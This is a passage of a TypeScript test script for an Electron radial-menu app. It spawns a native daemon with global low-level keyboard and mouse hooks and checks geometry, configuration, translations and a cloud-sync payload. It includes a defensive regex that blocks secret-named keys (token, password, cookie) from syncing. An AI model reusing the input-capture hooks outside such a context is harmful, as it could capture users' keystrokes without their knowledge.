import "./test-services-env.mts";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { spawn, execFileSync } from "node:child_process";
import { createRequire } from "node:module";
import { fileURLToPath } from "node:url";
import { packAsar, readAsarHeader, readAsarFile } from "./pack-asar.mjs";
import {
  getRadii,
  pointToClockAngleDeg,
  angleToSliceIndex,
  resolveRadialHit,
} from "../src/core/wheelGeometry.ts";
import {
  ACTION_CATEGORIES,
  ACTION_CATALOG,
  inferSliceMetadata,
} from "../src/core/actionCatalog.ts";
import {
  LANGUAGE_OPTIONS,
  SUPPORTED_LOCALES,
  resolveLocale,
  t,
  trText,
} from "../src/core/i18n.ts";
import {
  tp,
  getSkinLabel,
  getRingModeLabel,
  getProfileModeText,
  getDpiModeText,
} from "../src/core/i18nPanels.ts";
import {
  WHEEL_SKINS,
  WHEEL_RING_MODES,
  TILE_COUNT_PRESETS,
  resizeProfileRing1NonDestructive,
  shortProfileLabel,
} from "../src/core/wheelSkinModel.ts";
import { generateQrMatrix } from "../src/core/qrCodeSvg.ts";
import type { WheelSlice } from "../src/types/wheel.ts";
import { checkBrowserSignIn } from "./check-browser-signin.mts";
import { checkNativeResources } from "./check-native-resources.mts";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const root = path.resolve(__dirname, "..");
const require = createRequire(import.meta.url);

function logPass(label: string) {
  console.log(`  ✓ ${label}`);
}

async function testNativeDaemon(exePath: string): Promise<void> {
  if (process.platform !== "win32") {
    logPass("Plateforme non-Windows : test daemon Win32 ignoré");
    return;
  }

  await new Promise<void>((resolve, reject) => {
    const proc = spawn(exePath, [], {
      stdio: ["pipe", "pipe", "pipe"],
      windowsHide: true,
    });

    const timeout = setTimeout(() => {
      proc.kill();
      reject(new Error("Timeout lors du test de native/wheel-hook.exe"));
      // list_audio_sessions opens the session manager of the default output: on a
      // Bluetooth headset this can take ~6 s, hence the margin.
    }, 15000);

    const events: Record<string, any>[] = [];
    let buffer = "";

    const send = (obj: Record<string, any>) => {
      proc.stdin.write(JSON.stringify(obj) + "\n");
    };

    proc.stdout.setEncoding("utf8");
    proc.stdout.on("data", (chunk: string) => {
      buffer += chunk;
      let nl: number;
      while ((nl = buffer.indexOf("\n")) >= 0) {
        const line = buffer.slice(0, nl).trim();
        buffer = buffer.slice(nl + 1);
        if (!line) continue;
        const msg = JSON.parse(line);
        events.push(msg);

        if (msg.ev === "ready") {
          assert.equal(msg.mouseHook, true, "WH_MOUSE_LL doit être actif");
          assert.equal(msg.keyboardHook, true, "WH_KEYBOARD_LL doit être actif");
          assert.equal(msg.smtc, true, "Le support WinRT SMTC doit être compilé et actif");
          assert.equal(typeof msg.isAdmin, "boolean", "ready doit exposer isAdmin (booléen)");
          send({ cmd: "ping", reqId: "t_ping" });
          send({ cmd: "rehook", reqId: "t_rehook" });
          send({ cmd: "get_audio", reqId: "t_audio" });
          send({ cmd: "list_audio_devices", reqId: "t_devs" });
          send({ cmd: "list_audio_sessions", reqId: "t_sess" });
          send({ cmd: "list_open_windows", reqId: "t_wins" });
          send({ cmd: "get_foreground", reqId: "t_fg" });
          send({ cmd: "pick_color", x: 12, y: 12, reqId: "t_col" });
          send({ cmd: "check_permissions", reqId: "t_perm" });
        }

        const gotPing = events.find((e) => e.reqId === "t_ping" && e.ev === "pong");
        const gotRehook = events.find((e) => e.reqId === "t_rehook" && e.ev === "rehooked");
        const gotAudio = events.find((e) => e.reqId === "t_audio" && e.ev === "audio_state");
        const gotDevs = events.find((e) => e.reqId === "t_devs" && e.ev === "audio_devices");
        const gotSess = events.find((e) => e.reqId === "t_sess" && e.ev === "audio_sessions");
        const gotWins = events.find((e) => e.reqId === "t_wins" && e.ev === "open_windows");
        const gotFg = events.find((e) => e.reqId === "t_fg" && e.ev === "foreground_state");
        const gotCol = events.find((e) => e.reqId === "t_col" && e.ev === "color_picked");
        const gotPerm = events.find((e) => e.reqId === "t_perm" && e.ev === "permissions_state");

        if (
          gotPing &&
          gotRehook &&
          gotAudio &&
          gotDevs &&
          gotSess &&
          gotWins &&
          gotFg &&
          gotCol &&
          gotPerm
        ) {
          assert.equal(gotRehook.mouseHook, true, "rehook doit réarmer WH_MOUSE_LL");
          assert.equal(gotRehook.keyboardHook, true, "rehook doit réarmer WH_KEYBOARD_LL");
          assert.equal(typeof gotPerm.isAdmin, "boolean", "check_permissions doit exposer isAdmin");
          assert.equal(typeof gotAudio.volume, "number");
          assert.ok(gotAudio.volume >= 0 && gotAudio.volume <= 100);
          assert.ok(Array.isArray(gotDevs.outputs), "list_audio_devices doit renvoyer outputs[]");
          assert.ok(Array.isArray(gotDevs.inputs), "list_audio_devices doit renvoyer inputs[]");
          assert.ok(Array.isArray(gotSess.sessions), "list_audio_sessions doit renvoyer sessions[]");
          assert.ok(Array.isArray(gotWins.windows), "list_open_windows doit renvoyer windows[]");
          assert.equal(gotPerm.accessibilityGranted, true, "check_permissions Win32 doit confirmer accessibilityGranted");
          assert.match(String(gotCol.hex), /^#[0-9A-Fa-f]{6}$/);
          clearTimeout(timeout);
          send({ cmd: "quit" });
          setTimeout(() => {
            if (!proc.killed) proc.kill();
            resolve();
          }, 80);
        }
      }
    });

    proc.on("error", (err) => {
      clearTimeout(timeout);
      reject(err);
    });
  });
}

async function main() {
  console.log("━━━ Kaona Wheel — Vérification complète (check.mts) ━━━");

  // 1. Build native daemon first so wheel-hook.exe is guaranteed fresh
  execFileSync(process.execPath, [path.join(root, "scripts", "build-native.mjs")], {
    cwd: root,
    stdio: "inherit",
  });

  // 2. Verify required icon & native assets (512x512 Unified Kaona Optical Orb Template)
  const requiredFiles = [
    "build/icon-master-512.png",
    "build/icon.ico",
    "build/icon.icns",
    "build/icon.png",
    "electron/icon.ico",
    "electron/icon.png",
    "public/app-icon.png",
    "public/orb-soft.png",
    "native/wheel-hook.cs",
    "native/wheel-hook.exe",
    "native/wheel-hook-macos.swift",
    "native/wheel-hook-linux.py",
    "scripts/build-macos-app.sh",
    "scripts/build-linux-deb.sh",
  ];
  for (const rel of requiredFiles) {
    const abs = path.join(root, rel);
    assert.ok(fs.existsSync(abs), `Fichier requis manquant : ${rel}`);
    const stat = fs.statSync(abs);
    assert.ok(stat.size > 256, `Fichier anormalement vide : ${rel}`);
  }
  for (const png512Rel of ["build/icon-master-512.png", "build/icon.png", "electron/icon.png", "public/app-icon.png"]) {
    const pngBuf = fs.readFileSync(path.join(root, png512Rel));
    assert.equal(pngBuf.toString("ascii", 12, 16), "IHDR", `Chunk IHDR attendu dans ${png512Rel}`);
    assert.equal(pngBuf.readUInt32BE(16), 512, `${png512Rel} doit faire exactement 512 px de large`);
    assert.equal(pngBuf.readUInt32BE(20), 512, `${png512Rel} doit faire exactement 512 px de haut`);
  }
  const icnsBuf = fs.readFileSync(path.join(root, "build", "icon.icns"));
  assert.equal(icnsBuf.toString("ascii", 0, 4), "icns", "En-tête ICNS invalide dans build/icon.icns");
  const icoBuf = fs.readFileSync(path.join(root, "build", "icon.ico"));
  assert.equal(icoBuf.readUInt16LE(0), 0, "En-tête ICO invalide (reserved)");
  assert.equal(icoBuf.readUInt16LE(2), 1, "En-tête ICO invalide (type=1)");
  assert.ok(icoBuf.readUInt16LE(4) >= 5, "build/icon.ico doit être multi-tailles (>= 5 résolutions)");
  const indexHtmlSrc = fs.readFileSync(path.join(root, "index.html"), "utf8");
  assert.ok(indexHtmlSrc.includes('<html lang="en"'), "index.html doit avoir lang=\"en\" par défaut avant hydratation");
  logPass("Icônes Kaona Wheel normalisées 512×512 (.png + .ico 7 tailles + .icns + OrbSoft) & binaire natif présents");

  // 3. Verify radial geometry, flick directions, concentric rings & Push-Past
  assert.equal(pointToClockAngleDeg(0, -100), 0, "Haut = 0°");
  assert.equal(pointToClockAngleDeg(100, 0), 90, "Droite = 90°");
  assert.equal(pointToClockAngleDeg(0, 100), 180, "Bas = 180°");
  assert.equal(pointToClockAngleDeg(-100, 0), 270, "Gauche = 270°");

  assert.equal(angleToSliceIndex(0, 8), 0);
  assert.equal(angleToSliceIndex(350, 8), 0);
  assert.equal(angleToSliceIndex(18, 8), 0);
  assert.equal(angleToSliceIndex(90, 8), 2);
  assert.equal(angleToSliceIndex(180, 8), 4);
  assert.equal(angleToSliceIndex(270, 8), 6);

  const mockRing1: WheelSlice[] = Array.from({ length: 8 }, (_, i) => ({
    id: `r1_${i}`,
    label: `Action R1 ${i}`,
    icon: "Zap",
    action: { type: "shortcut", keys: ["Ctrl", "C"] },
    ...(i === 0
      ? {
          pushPast: {
            mode: "arc_slider" as const,
            sliderKind: "volume" as const,
            label: "Volume Système",
          },
        }
      : {}),
  }));

  const mockRing2: WheelSlice[] = Array.from({ length: 8 }, (_, i) => ({
    id: `r2_${i}`,
    label: `Action R2 ${i}`,
    icon: "Grid",
    action: { type: "window_snap", snapMode: "left" },
    ...(i === 2
      ? {
          pushPast: {
            mode: "sub_fan" as const,
            items: [
              { id: "sf_0", label: "Moitié Gauche", icon: "PanelLeft", action: { type: "window_snap", snapMode: "left" } },
              { id: "sf_1", label: "Centrer 75%", icon: "Maximize2", action: { type: "window_snap", snapMode: "center75" } },
              { id: "sf_2", label: "Moitié Droite", icon: "PanelRight", action: { type: "window_snap", snapMode: "right" } },
            ],
          },
        }
      : {}),
  }));

  const radii = getRadii(1.0, true);
  assert.ok(radii.hubRadius < radii.ring1Inner && radii.ring1Outer < radii.ring2Outer);

  const hubHit = resolveRadialHit({ dx: 8, dy: -10, ring1: mockRing1, ring2: mockRing2 });
  assert.equal(hubHit.zone, "hub");
  assert.equal(hubHit.slice, null);

  const r1Hit = resolveRadialHit({ dx: 0, dy: -120, ring1: mockRing1, ring2: mockRing2 });
  assert.equal(r1Hit.zone, "ring1");
  assert.equal(r1Hit.activeRing, 1);
  assert.equal(r1Hit.sliceIndex, 0);

  const r2Hit = resolveRadialHit({ dx: 205, dy: 0, ring1: mockRing1, ring2: mockRing2 });
  assert.equal(r2Hit.zone, "ring2");
  assert.equal(r2Hit.activeRing, 2);
  assert.equal(r2Hit.sliceIndex, 2);

  const forcedR1Hit = resolveRadialHit({
    dx: 205,
    dy: 0,
    ring1: mockRing1,
    ring2: mockRing2,
    forcedRing: 1,
  });
  assert.equal(forcedR1Hit.activeRing, 1);

  // Push-Past Sub-Fan (East = 90°, dist = 265 > ring2Outer + 10)
  const fanLeft = resolveRadialHit({ dx: 255, dy: -90, ring1: mockRing1, ring2: mockRing2 });
  const fanCenter = resolveRadialHit({ dx: 265, dy: 0, ring1: mockRing1, ring2: mockRing2 });
  const fanRight = resolveRadialHit({ dx: 255, dy: 90, ring1: mockRing1, ring2: mockRing2 });
  assert.equal(fanCenter.zone, "push_past");
  assert.equal(fanCenter.subSliceIndex, 1);
  assert.equal(fanLeft.subSliceIndex, 0);
  assert.equal(fanRight.subSliceIndex, 2);

  // Push-Past Radial Arc Slider (North = 0°, dist = 265, blooms Ring 1 Push-Past slider when bloomed/locked)
  const sliderMin = resolveRadialHit({
    dx: -230,
    dy: -140,
    ring1: mockRing1,
    ring2: mockRing2,
    lockedPushPast: { ring: 1, sliceIndex: 0 },
  });
  const sliderMid = resolveRadialHit({
    dx: 0,
    dy: -265,
    ring1: mockRing1,
    ring2: mockRing2,
    bloomedRing1Slice: 0,
  });
  const sliderMax = resolveRadialHit({
    dx: 230,
    dy: -140,
    ring1: mockRing1,
    ring2: mockRing2,
    lockedPushPast: { ring: 1, sliceIndex: 0 },
  });
  assert.equal(sliderMid.zone, "push_past");
  assert.equal(sliderMid.arcPercent, 50);
  assert.equal(sliderMin.arcPercent, 0);
  assert.equal(sliderMax.arcPercent, 100);

  // Ring 1 Dwell-to-Bloom bridge verification:
  // 1) Inside Ring 1 with bloomedRing1Slice=0 -> stays "ring1" so normal click still fires primary action
  const r1StillClickable = resolveRadialHit({
    dx: 0,
    dy: -120,
    ring1: mockRing1,
    ring2: mockRing2,
    bloomedRing1Slice: 0,
  });
  assert.equal(r1StillClickable.zone, "ring1");
  // 2) Pushing across Ring 2 radius (dy = -195) with bloomedRing1Slice=0 -> bridges directly to Ring 1 push_past!
  const r1BridgedAcrossR2 = resolveRadialHit({
    dx: 0,
    dy: -195,
    ring1: mockRing1,
    ring2: mockRing2,
    bloomedRing1Slice: 0,
  });
  assert.equal(r1BridgedAcrossR2.zone, "push_past");
  assert.equal(r1BridgedAcrossR2.activeRing, 1);
  // 3) Fast flick without bloomedRing1Slice at dy = -195 -> hits Ring 2 immediately!
  const fastFlickToR2 = resolveRadialHit({
    dx: 0,
    dy: -195,
    ring1: mockRing1,
    ring2: mockRing2,
    bloomedRing1Slice: null,
  });
  assert.equal(fastFlickToR2.zone, "ring2");
  assert.equal(fastFlickToR2.activeRing, 2);

  // Verify Bottom Hemisphere (South = 180°, sliceIndex = 4) Arc Slider moves Left (0%) -> Right (100%) without inversion!
  const mockRing2WithSouthSlider: WheelSlice[] = mockRing2.map((sl, i) =>
    i === 4
      ? {
          ...sl,
          pushPast: {
            mode: "arc_slider" as const,
            sliderKind: "brightness" as const,
            label: "Luminosité SunsetScreen",
          },
        }
      : sl
  );
  const southLeft = resolveRadialHit({
    dx: -230,
    dy: 140,
    ring1: mockRing1,
    ring2: mockRing2WithSouthSlider,
    lockedPushPast: { ring: 2, sliceIndex: 4 },
  });
  const southMid = resolveRadialHit({
    dx: 0,
    dy: 255,
    ring1: mockRing1,
    ring2: mockRing2WithSouthSlider,
  });
  const southRight = resolveRadialHit({
    dx: 230,
    dy: 140,
    ring1: mockRing1,
    ring2: mockRing2WithSouthSlider,
    lockedPushPast: { ring: 2, sliceIndex: 4 },
  });
  assert.equal(southMid.zone, "push_past");
  assert.equal(southMid.arcPercent, 50, "Centre Bas (180°) doit être à 50%");
  assert.equal(southLeft.arcPercent, 0, "Gauche Bas (dx < 0) doit être à 0%");
  assert.equal(southRight.arcPercent, 100, "Droite Bas (dx > 0) doit être à 100%");
  logPass("Géométrie radiale (Hold, Flick 8 directions, Anneaux 1/2, Push-Past Sub-Fan & Arc Slider Nord/Sud) validée");

  // 4. Verify Default Config v2.5.7, macOS Polish, Per-OS Dissociated Shortcuts, Unified Kaona Inter UI, Mouse DPI Modes & Global-Everywhere Default Mode
  const { DEFAULT_CONFIG } = require("../electron/default-config.cjs");
  assert.equal(DEFAULT_CONFIG.version, JSON.parse(fs.readFileSync(path.join(root, "package.json"), "utf8")).version, "Version de la config par défaut = version de l'app");
  assert.ok(Array.isArray(DEFAULT_CONFIG.settings.mouseDpiPresets) && DEFAULT_CONFIG.settings.mouseDpiPresets.length >= 3, "mouseDpiPresets[] requis");
  assert.equal(DEFAULT_CONFIG.settings.appProfilesEnabled, false, "Même roue partout (Profil Global) requis par défaut");
  assert.equal(DEFAULT_CONFIG.settings.onboardingCompleted, false);
  assert.equal(DEFAULT_CONFIG.settings.clipboardPrivacyGuard, true);
  assert.equal(DEFAULT_CONFIG.settings.clipboardPaused, false);
  assert.equal(DEFAULT_CONFIG.settings.trigger.kind, "key");
  assert.equal(DEFAULT_CONFIG.settings.trigger.key, "Space");
  assert.equal(DEFAULT_CONFIG.settings.trigger.alt, true);
  assert.equal(DEFAULT_CONFIG.settings.trigger.win, false, "Aucun raccourci par défaut avec la touche Windows");
  assert.equal(DEFAULT_CONFIG.settings.secondaryTrigger.enabled, false);
  assert.equal(DEFAULT_CONFIG.settings.language, "auto");
  assert.equal(DEFAULT_CONFIG.settings.wheelSkin, "kaona_glass");
  assert.equal(DEFAULT_CONFIG.settings.wheelRingMode, "paged_single");
  assert.equal(DEFAULT_CONFIG.settings.ring1DwellMs, 185);
  assert.equal(DEFAULT_CONFIG.settings.albumCoverHubBg, true);
  assert.equal(DEFAULT_CONFIG.settings.dropToWheelEnabled, true);
  assert.equal(DEFAULT_CONFIG.settings.magicSelectionRingAuto, false);
  assert.equal(DEFAULT_CONFIG.settings.kaonaCloudAutoSync, true);
  assert.ok(Array.isArray(DEFAULT_CONFIG.settings.excludedExes), "excludedExes[] requis");
  assert.ok(Array.isArray(DEFAULT_CONFIG.deletedProfileIds), "deletedProfileIds[] requis");
  assert.ok(Array.isArray(DEFAULT_CONFIG.snippets) && DEFAULT_CONFIG.snippets.length >= 4, "snippets[] requis");

  // Verify 6 Visual Skins, 3 Ring Architecture Modes, shortProfileLabel & Non-Destructive Tile Count Resizing
  assert.equal(WHEEL_SKINS.length, 6, "6 skins visuels Kaona Wheel attendus");
  assert.equal(WHEEL_RING_MODES.length, 3, "3 modes d'architecture d'anneaux attendus");
  assert.deepEqual([...TILE_COUNT_PRESETS], [4, 6, 8, 10, 12]);
  assert.equal(shortProfileLabel("Global (MX Master 3 & Kaona)"), "Global");
  assert.equal(shortProfileLabel("Global (MX Master 3)"), "Global");
  assert.equal(shortProfileLabel("DaVinci Resolve"), "DaVinci Resolve");

  const globalProf = structuredClone(DEFAULT_CONFIG.profiles[0]);
  const orig8Ids = globalProf.ring1.map((s: WheelSlice) => s.id);
  assert.equal(orig8Ids.length, 8);
  const shrunk4 = resizeProfileRing1NonDestructive(globalProf, 4);
  assert.equal(shrunk4.ring1.length, 4);
  assert.deepEqual(
    shrunk4.ring1.map((s: WheelSlice) => s.id),
    [orig8Ids[0], orig8Ids[2], orig8Ids[4], orig8Ids[6]],
    "Passage 8 -> 4 tuiles doit conserver les 4 points cardinaux Nord/Est/Sud/Ouest"
  );
  const restored8 = resizeProfileRing1NonDestructive(shrunk4, 8);
  assert.deepEqual(
    restored8.ring1.map((s: WheelSlice) => s.id),
    orig8Ids,
    "Passage 4 -> 8 tuiles doit restaurer intégralement les 8 raccourcis sans perte"
  );

  // Verify 15-Language i18n + English default fallback
  assert.equal(SUPPORTED_LOCALES.length, 15, "15 langues officielles Kaona attendues");
  assert.equal(resolveLocale("auto", "unknown-XX"), "en", "Anglais requis par défaut si langue inconnue");
  assert.equal(resolveLocale("auto", ""), "en", "Anglais requis par défaut si vide");
  assert.equal(resolveLocale("auto", "fr-FR"), "fr", "Auto-détection Français requise");
  assert.equal(resolveLocale("auto", "de-DE"), "de", "Auto-détection Allemand requise");
  assert.equal(resolveLocale("auto", "tr-TR"), "tr", "Auto-détection Turc requise");
  assert.equal(resolveLocale("auto", "ar-SA"), "ar", "Auto-détection Arabe requise");
  assert.equal(resolveLocale("auto", "sv-SE"), "sv", "Auto-détection Suédois requise");
  assert.equal(resolveLocale("ja", "fr-FR"), "ja", "Sélection manuelle Japonais prioritaire");
  assert.equal(t("en", "tab.settings"), "Settings");
  assert.equal(t("fr", "tab.settings"), "Paramètres");
  assert.equal(t("ar", "tab.settings"), "الإعدادات");
  assert.equal(t("tr", "tab.settings"), "Ayarlar");
  assert.equal(t("sv", "tab.settings"), "Inställningar");
  assert.equal(trText("en", "Apps Ouvertes"), "Open Apps");
  assert.equal(trText("fr", "Apps Ouvertes"), "Apps Ouvertes");
  assert.equal(trText("fr", "Open Apps"), "Apps Ouvertes");
  assert.equal(trText("en", "Open Apps"), "Open Apps");
  assert.equal(trText("en", "Primary+Shift+N"), "Ctrl+Shift+N");
  for (const loc of SUPPORTED_LOCALES) {
    const tr = trText(loc, "Open Apps");
    assert.ok(tr && tr.length > 0, `trText vide pour ${loc}`);
    if (loc !== "en" && loc !== "nl") {
      assert.notEqual(tr, "Open Apps", `La langue ${loc} doit traduire 'Open Apps'`);
    }
  }
  assert.equal(DEFAULT_CONFIG.settings.flickMaxMs, 260);
  assert.equal(DEFAULT_CONFIG.settings.flickMinPx, 38);
  assert.equal(DEFAULT_CONFIG.settings.tapMaxMs, 380);
  assert.equal(DEFAULT_CONFIG.settings.tapBehavior, "custom_action");
  assert.deepEqual(DEFAULT_CONFIG.settings.tapAction, {
    type: "kaona_speech",
    mode: "handsfree",
  });
  assert.equal(DEFAULT_CONFIG.profiles[0].ring1[0].action.actionId, "task_view");
  assert.equal(DEFAULT_CONFIG.profiles[0].ring1[0].pushPast.dynamicKind, "open_windows");
  assert.equal(DEFAULT_CONFIG.profiles[0].ring1[2].action.actionId, "cast_connect");
  assert.equal(DEFAULT_CONFIG.profiles[0].ring1[2].icon, "Bluetooth");
  assert.ok(DEFAULT_CONFIG.profiles.length >= 10, "Au moins 10 profils modèles attendus (Global + Antigravity, Claude, Resolve, Adobe, YouTube, Figma...)");
  assert.equal(DEFAULT_CONFIG.profiles[0].id, "global");
  assert.equal(DEFAULT_CONFIG.profiles[0].enabled, true, "Le profil Global doit toujours être actif");
  for (const prof of DEFAULT_CONFIG.profiles) {
    if (prof.id !== "global") {
      assert.equal(
        prof.enabled,
        false,
        `Le profil modèle '${prof.id}' doit être désactivé par défaut (opt-in) pour ne jamais écraser les gestes Global`
      );
    }
  }
  const profileIds = new Set(DEFAULT_CONFIG.profiles.map((p: { id: string }) => p.id));
  for (const expectedId of ["global", "antigravity", "claude-code", "davinci-resolve", "adobe-suite", "youtube-streaming", "figma-design", "browser", "code", "explorer"]) {
    assert.ok(profileIds.has(expectedId), `Profil intégré manquant : ${expectedId}`);
  }
  const explorerProf = DEFAULT_CONFIG.profiles.find((p: { id: string }) => p.id === "explorer");
  const dlSlice = explorerProf?.ring1?.find((s: { id: string }) => s.id === "e-6");
  assert.equal(dlSlice?.pushPast?.dynamicKind, "recent_downloads", "La tranche Téléchargements d'Explorer doit exposer recent_downloads en Push-Past");
  for (const prof of DEFAULT_CONFIG.profiles) {
    assert.ok(prof.ring1.length >= 4 && prof.ring1.length <= 12, `Profil ${prof.id}: Ring 1 hors bornes 4..12`);
  }
  assert.ok(DEFAULT_CONFIG.macros.length >= 8, "Macros par défaut attendues");

  // Verify visual Action Categories & Searchable Catalog (strictly zero emojis)
  const emojiRegex = /\p{Extended_Pictographic}/u;
  assert.ok(ACTION_CATEGORIES.length >= 9, "Au moins 9 catégories visuelles attendues");
  assert.ok(ACTION_CATALOG.length >= 65, "Catalogue d'actions enrichi attendu (>= 65 actions)");
  for (const opt of LANGUAGE_OPTIONS) {
    assert.ok(
      !emojiRegex.test(opt.nativeName) && !emojiRegex.test(opt.code),
      `Aucun émoji autorisé dans LANGUAGE_OPTIONS (${opt.id})`
    );
  }
  for (const cat of ACTION_CATEGORIES) {
    assert.ok(!emojiRegex.test(cat.label) && !emojiRegex.test(cat.description), `Aucun émoji autorisé dans la catégorie ${cat.id}`);
  }
  for (const item of ACTION_CATALOG) {
    assert.ok(!emojiRegex.test(item.label) && !emojiRegex.test(item.subtitle), `Aucun émoji autorisé dans l'action ${item.id}`);
  }
  const btMeta = inferSliceMetadata({ type: "system_action", actionId: "cast_connect" });
  assert.equal(btMeta.icon, "Bluetooth");
  assert.ok(btMeta.label.includes("Bluetooth"));
  const deskMeta = inferSliceMetadata({ type: "system_action", actionId: "show_desktop" });
  assert.equal(deskMeta.icon, "Monitor");
  const pinMeta = inferSliceMetadata({ type: "system_action", actionId: "pin_window_topmost" });
  assert.equal(pinMeta.icon, "Pin");
  const convMeta = inferSliceMetadata({ type: "tool_open", tool: "converter" });
  assert.equal(convMeta.icon, "Sliders");
  const portsMeta = inferSliceMetadata({ type: "tool_open", tool: "ports" });
  assert.equal(portsMeta.icon, "TerminalSquare");
  const qrMeta = inferSliceMetadata({ type: "tool_open", tool: "qrcode" });
  assert.equal(qrMeta.icon, "Grid2x2");
  const awakeMeta = inferSliceMetadata({ type: "system_action", actionId: "keep_awake_toggle" });
  assert.equal(awakeMeta.icon, "Zap");
  const sunsetMeta = inferSliceMetadata({ type: "system_action", actionId: "sunset_toggle" });
  assert.equal(sunsetMeta.icon, "Sun");
  const cinemaMeta = inferSliceMetadata({ type: "system_action", actionId: "cinema_focus_dimmer" });
  assert.equal(cinemaMeta.icon, "Film");
  const rmMeta = inferSliceMetadata({ type: "tool_open", tool: "roadmaps" });
  assert.equal(rmMeta.icon, "Compass");
  const lsMeta = inferSliceMetadata({ type: "tool_open", tool: "localsend" });
  assert.equal(lsMeta.icon, "Send");

  // Verify Offline ISO/IEC 18004 QR Code Matrix Generator
  const qrMat = generateQrMatrix("https://www.example.com");
  assert.ok(qrMat.length >= 21 && qrMat.length === qrMat[0].length, "Matrice QR Code carrée valide attendue");

  const { inspectLogiOptionsAndKaonaSpeech } = require("../electron/logi-importer.cjs");
  assert.equal(typeof inspectLogiOptionsAndKaonaSpeech, "function");

  const {
    hydrateDynamicSlices,
    buildDropFileSlices,
    detectSelectionContextHint,
    stripTrackingParamsFromUrl,
    parseColorToRgb,
    transformSelectionText,
  } = require("../electron/integrations-engine.cjs");
  assert.equal(transformSelectionText("hello world", "case_cycle").text, "Hello World");
  assert.equal(transformSelectionText("Mon Titre Épique !", "slugify").text, "mon-titre-epique");
  assert.equal(transformSelectionText("Ligne 1\nLigne 2", "clean_text").text, "Ligne 1 Ligne 2");
  assert.equal(transformSelectionText("Kaona Wheel", "count_stats").stats.words, 2);
  const hydratedR2 = hydrateDynamicSlices(DEFAULT_CONFIG.profiles[0].ring2, {
    outputs: [{ id: "dev1", name: "Headphones (Bose Stereo)", flow: "render", isDefault: true }],
    inputs: [{ id: "mic1", name: "Line 1/2 (M-Audio AIR 192 4)", flow: "capture", isDefault: true }],
  });
  assert.equal(hydratedR2[0].pushPast.mode, "sub_fan");
  assert.equal(hydratedR2[0].pushPast.items[0].icon, "Bluetooth");
  assert.ok(hydratedR2[0].pushPast.items.some((it: { icon: string }) => it.icon === "Check"));

  const hydratedR1 = hydrateDynamicSlices(
    DEFAULT_CONFIG.profiles[0].ring1,
    { outputs: [], inputs: [] },
    [{ hwnd: 12345, appLabel: "Antigravity", title: "Antigravity", iconDataUrl: "data:image/png;base64,AA==" }]
  );
  assert.equal(hydratedR1[0].pushPast.mode, "sub_fan");
  assert.equal(hydratedR1[0].pushPast.items[0].action.type, "focus_window");
  assert.equal(hydratedR1[0].pushPast.items[0].customIconUrl, "data:image/png;base64,AA==");

  // Drop2Wheel contextual slice sets (image, video, audio, document)
  for (const samplePath of ["C:\\test\\photo.png", "C:\\test\\clip.mp4", "C:\\test\\track.mp3", "C:\\test\\brief.pdf"]) {
    const dropSlices = buildDropFileSlices([samplePath], [{ id: "macbook", name: "MacBook Pro" }]);
    assert.equal(dropSlices.length, 8, `Drop2Wheel doit générer 8 tranches radiales pour ${samplePath}`);
    for (const ds of dropSlices) {
      assert.equal(ds.action.type, "drop_file_action");
      assert.ok(!emojiRegex.test(ds.label), `Aucun émoji autorisé dans Drop2Wheel (${ds.label})`);
    }
  }

  // Anneau Magique Contextuel à la sélection (color, url, json, text)
  const colHint = detectSelectionContextHint("#2aa6a0");
  assert.equal(colHint?.kind, "color");
  assert.ok((colHint?.slices?.length ?? 0) >= 6 && (colHint?.slices?.length ?? 0) <= 8, "Anneau magique Couleur doit proposer 6 à 8 actions");
  assert.deepEqual(parseColorToRgb("#2aa6a0"), { r: 42, g: 166, b: 160 });

  const jsonHint = detectSelectionContextHint('{"kaona":true}');
  assert.equal(jsonHint?.kind, "json");
  assert.ok((jsonHint?.slices?.length ?? 0) >= 6 && (jsonHint?.slices?.length ?? 0) <= 8, "Anneau magique JSON doit proposer 6 à 8 actions");

  const dirtyUrl = "https://example.com/projets?utm_source=x&fbclid=123&tab=wheel";
  assert.equal(stripTrackingParamsFromUrl(dirtyUrl), "https://example.com/projets?tab=wheel");
  const urlHint = detectSelectionContextHint(dirtyUrl, { isActiveSelection: true });
  assert.equal(urlHint?.kind, "url");
  assert.ok((urlHint?.slices?.length ?? 0) >= 6 && (urlHint?.slices?.length ?? 0) <= 8, "Anneau magique URL doit proposer 6 à 8 actions");

  const txtHint = detectSelectionContextHint("Note pour la roadmap Kaona Wheel v2.2", { isActiveSelection: true });
  assert.equal(txtHint?.kind, "text");
  assert.equal(txtHint?.slices?.length, 8, "Anneau magique Texte doit proposer 8 actions");

  // Kaona ID Cloud Sync schema, per-OS shortcut dissociation & security checks
  const {
    profileCloudKey,
    platformInputCloudKey,
    isSafeSettingKey,
    buildCloudEntriesFromConfig,
  } = require("../electron/kaona-sync.cjs");
  assert.equal(platformInputCloudKey("darwin"), "wheel.input.darwin");
  assert.equal(platformInputCloudKey("win32"), "wheel.input.win32");
  assert.equal(platformInputCloudKey("linux"), "wheel.input.linux");
  const forbiddenCloudKeyRe = /key|token|secret|password|passwd|session|salt|cookie/i;
  const validCloudKeyRe = /^[a-z][a-zA-Z0-9:_.-]{0,63}$/;
  const cloudEntries = buildCloudEntriesFromConfig(DEFAULT_CONFIG);
  assert.ok(cloudEntries["wheel.prefs"], "wheel.prefs requis dans le payload Kaona Cloud");
  assert.equal(cloudEntries["wheel.prefs"].trigger, undefined, "trigger ne doit pas être partagé entre Mac et Windows dans wheel.prefs");
  assert.equal(cloudEntries["wheel.prefs"].secondaryTrigger, undefined, "secondaryTrigger ne doit pas être partagé entre Mac et Windows dans wheel.prefs");
  assert.ok(cloudEntries[platformInputCloudKey()], "wheel.input.<os> requis pour dissocier les raccourcis Mac/Windows");
  assert.ok(cloudEntries["wheel.p.index"], "wheel.p.index requis dans le payload Kaona Cloud");
  assert.ok(cloudEntries[profileCloudKey("global")], "Profil global requis dans le payload Kaona Cloud");
  for (const [ck, cv] of Object.entries(cloudEntries)) {
    assert.ok(isSafeSettingKey(ck) && validCloudKeyRe.test(ck), `Clé Kaona Cloud invalide : ${ck}`);
    assert.ok(!forbiddenCloudKeyRe.test(ck), `Clé Kaona Cloud interdite par filtre SECRET : ${ck}`);
    const byteLen = Buffer.byteLength(JSON.stringify(cv), "utf8");
    assert.ok(byteLen < 15200, `Entrée Kaona Cloud ${ck} trop volumineuse (${byteLen} octets >= 15200)`);
  }

  const studioSrc = fs.readFileSync(path.join(root, "src", "components", "StudioDashboard.tsx"), "utf8");
